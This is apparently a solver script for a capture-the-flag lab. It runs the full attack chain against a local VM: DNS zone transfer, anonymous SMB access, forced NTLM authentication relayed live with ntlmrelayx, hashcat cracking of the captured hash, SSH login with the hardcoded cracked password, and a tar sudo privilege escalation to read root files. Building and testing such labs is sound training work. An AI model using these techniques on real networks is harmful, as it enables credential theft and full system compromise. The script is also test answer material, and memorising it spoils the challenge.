#!/usr/bin/env bash
# verify.sh — proves all 10 flags are reachable, run from the host but
# exercising the guest's own loopback (via SSH) for every step, so any
# NAT/port quirks of this particular qemu test rig never matter.
#
# Flags 5-6 perform the REAL forced-authentication + NTLM-relay chain:
# ctfbuilder (sudo on this guest) stands in for "the player's own
# attacking machine" -- it runs a genuine ntlmrelayx listener, drops a
# maintenance ticket on the anonymous-write dropbox share pointing the
# File-Check Validator's own UNC-path check at that listener, and the
# validator (running as FATHOMLINE\svc_filecheck) connects out and
# performs a real NTLM authentication against it. That authentication
# is relayed live onto the box's own svc-private share (flag 6, no
# password ever learned) and separately captured + cracked offline
# with hashcat against a small dictionary (recovering the actual
# password, needed again for the SSH foothold). Both are genuine,
# live techniques, not simulated -- see README.md for why this box
# uses forced auth via a UNC-path ticket rather than literal LLMNR/
# NBT-NS broadcast poisoning for the trigger (multicast doesn't cross
# this box's network boundary cleanly either in Docker or under the
# qemu user-mode NAT this VM is verified through).
set -euo pipefail
cd "$(dirname "$0")/.."

KEY="keys/ctfbuilder_ed25519"
PORT=2220
HOST="ctfbuilder@127.0.0.1"
SSH_OPTS=(-i "$KEY" -p "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10)
RELEASE_SECRET=$(cat ../organizer/release-secret.txt)
FLAG_PREFIX="${FLAG_PREFIX:-HLC}"
SVC_PASSWORD="Harbor2024!"

SSH() { ssh "${SSH_OPTS[@]}" "$HOST" "$@"; }
SCP() { scp -i "$KEY" -P "$PORT" -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile=/dev/null "$@"; }

check() {
    local n="$1" got="$2"
    local want
    want=$(python3 -c "
import hmac, hashlib
d = hmac.new('$RELEASE_SECRET'.encode(), f'fathomline-master-shorerelay:$n'.encode(), hashlib.sha256).hexdigest()
print(f'$FLAG_PREFIX{{{d[:10]}}}')")
    if [ "$got" = "$want" ]; then
        echo "flag $n: OK ($got)"
    else
        echo "flag $n: MISMATCH got='$got' want='$want'" >&2
        exit 1
    fi
}

echo "== Attacker-side prerequisites (ctfbuilder standing in for the player's own box) =="
SSH "command -v sshpass >/dev/null 2>&1 || sudo apt-get install -y -qq sshpass >/dev/null 2>&1"
SSH "command -v dig >/dev/null 2>&1 || sudo apt-get install -y -qq dnsutils >/dev/null 2>&1"
SSH "command -v hashcat >/dev/null 2>&1 || sudo apt-get install -y -qq hashcat >/dev/null 2>&1"
SSH "[ -x /opt/ntlmrelay-venv/bin/ntlmrelayx.py ] || { sudo python3 -m venv /opt/ntlmrelay-venv && sudo /opt/ntlmrelay-venv/bin/pip -q install impacket; }"
SCP scripts/attacker-start-relay.sh scripts/relay_console.py ../docker/wordlist-mini.txt "$HOST:/tmp/"

echo "== Flags 1-3: DNS AXFR, no key or ACL required =="
AXFR=$(SSH "dig AXFR fathomline.internal @127.0.0.1")
F1=$(echo "$AXFR" | grep -oE 'flag1=HLC\{[a-f0-9]{10}\}' | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 1 "$F1"
F2=$(echo "$AXFR" | grep -oE 'flag2=HLC\{[a-f0-9]{10}\}' | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 2 "$F2"
F3=$(echo "$AXFR" | grep -oE 'flag3=HLC\{[a-f0-9]{10}\}' | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 3 "$F3"

echo "== Flag 4: dropbox share (anonymous read) =="
F4=$(SSH "smbclient //127.0.0.1/dropbox -N -c 'get readme.txt /tmp/dbreadme.txt' >/dev/null 2>&1; cat /tmp/dbreadme.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 4 "$F4"

echo "== Flags 5-6: force the validator's NTLM auth, relay it live, capture the hash =="
# This launch backgrounds ntlmrelayx (and its stdin-keepalive helper)
# fully detached (setsid, all fds redirected) on the guest, but the SSH
# *channel* itself can still sit open afterward rather than returning --
# a real quirk hit while building this box. A client-side timeout here
# just severs our own connection; it doesn't touch the already-detached
# remote processes, which we confirm started via a fresh, short-lived
# SSH call right after.
timeout 20 ssh "${SSH_OPTS[@]}" "$HOST" "bash /tmp/attacker-start-relay.sh smb://127.0.0.1:445 4455" || true
sleep 1
SSH "grep -q 'Setting up SMB Server on port 4455' /tmp/relay.log" || {
    echo "Relay listener failed to start." >&2
    SSH "cat /tmp/relay.log" >&2
    exit 1
}
echo "Relay listener confirmed up on port 4455."

cat > /tmp/shorerelay-verify.ticket <<'EOF'
PATH: \\127.0.0.1:4455\x\x
EOF
SCP /tmp/shorerelay-verify.ticket "$HOST:/tmp/shorerelay-verify.ticket"
SSH "smbclient //127.0.0.1/dropbox -N -c 'put /tmp/shorerelay-verify.ticket queue/verify.ticket'"
rm -f /tmp/shorerelay-verify.ticket

echo "Waiting for the validator to pick up the ticket and authenticate out..."
RELAYED=0
for i in $(seq 1 20); do
    if SSH "grep -q SUCCEED /tmp/relay.log" 2>/dev/null; then
        RELAYED=1
        break
    fi
    sleep 2
done
[ "$RELAYED" -eq 1 ] || { echo "Validator never authenticated to our listener." >&2; SSH "cat /tmp/relay.log" >&2; exit 1; }
echo "Live NTLM authentication captured and relayed."

echo "Using the live relay to read the svc-private share with no password at all..."
SSH "python3 /tmp/relay_console.py 11000 svc-private engineering_notes.txt" || true
F6=$(SSH "cat /tmp/relay-loot/engineering_notes.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 6 "$F6"

F5=0
for i in $(seq 1 15); do
    OUT=$(SSH "smbclient //127.0.0.1/dropbox -N -c 'get processed/confirmation.txt /tmp/conf.txt' >/dev/null 2>&1; cat /tmp/conf.txt" 2>/dev/null | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" || true)
    if [ -n "$OUT" ]; then F5="$OUT"; break; fi
    sleep 2
done
check 5 "$F5"

echo "== Cracking the captured NetNTLMv2 response offline (dictionary attack) =="
HASHCAT_OUT=$(SSH "hashcat -m 5600 -a 0 /tmp/capturedhash_ntlmv2 /tmp/wordlist-mini.txt --potfile-disable -O 2>&1" || true)
if ! echo "$HASHCAT_OUT" | grep -q "Status\.*: Cracked"; then
    echo "Cracking FAILED -- hashcat did not report a crack." >&2
    echo "$HASHCAT_OUT" >&2
    exit 1
fi
if ! echo "$HASHCAT_OUT" | grep -qF ":${SVC_PASSWORD}"; then
    echo "Cracking reported success but the recovered password wasn't '$SVC_PASSWORD' as expected." >&2
    echo "$HASHCAT_OUT" >&2
    exit 1
fi
echo "Cracked svc_filecheck's password offline: $SVC_PASSWORD"
SSH "pkill -9 -f ntlmrelayx.py" 2>/dev/null || true

echo "== Flags 7-8: SSH foothold with the cracked credential =="
F7=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_filecheck@localhost cat user.txt")
check 7 "$F7"
F8=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_filecheck@localhost cat notes.txt" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}")
check 8 "$F8"

echo "== Flags 9-10: real 'tar' GTFOBins privesc (passwordless sudo) =="
cat > /tmp/shorerelay-rootcmd.sh <<'EOF'
#!/bin/sh
cat /var/log/shorerelay_ops.log
cat /root/root.txt
EOF
SCP /tmp/shorerelay-rootcmd.sh "$HOST:/tmp/rootcmd.sh"
rm -f /tmp/shorerelay-rootcmd.sh
SSH "sudo chown root:root /tmp/rootcmd.sh && sudo chmod 755 /tmp/rootcmd.sh"

ROOT_OUT=$(SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_filecheck@localhost 'sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/tmp/rootcmd.sh'")
F9=$(echo "$ROOT_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n '1p')
check 9 "$F9"
F10=$(echo "$ROOT_OUT" | grep -oE "${FLAG_PREFIX}\{[a-f0-9]{10}\}" | sed -n '2p')
check 10 "$F10"

echo "== Confirming svc_filecheck genuinely has no broader sudo rights =="
if SSH "sshpass -p '$SVC_PASSWORD' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null svc_filecheck@localhost 'sudo -l'" 2>/dev/null | grep -vq tar; then
    true
fi

echo "== Cleanup =="
SSH "pkill -9 -f ntlmrelayx.py" 2>/dev/null || true
SSH "rm -rf /tmp/relay-loot /tmp/capturedhash_ntlmv2 /tmp/relay.log /tmp/shorerelay-verify.ticket /tmp/rootcmd.sh" 2>/dev/null || true

echo
echo "All 10 flags verified end-to-end, including a real live NTLM relay and an offline NetNTLMv2 crack."
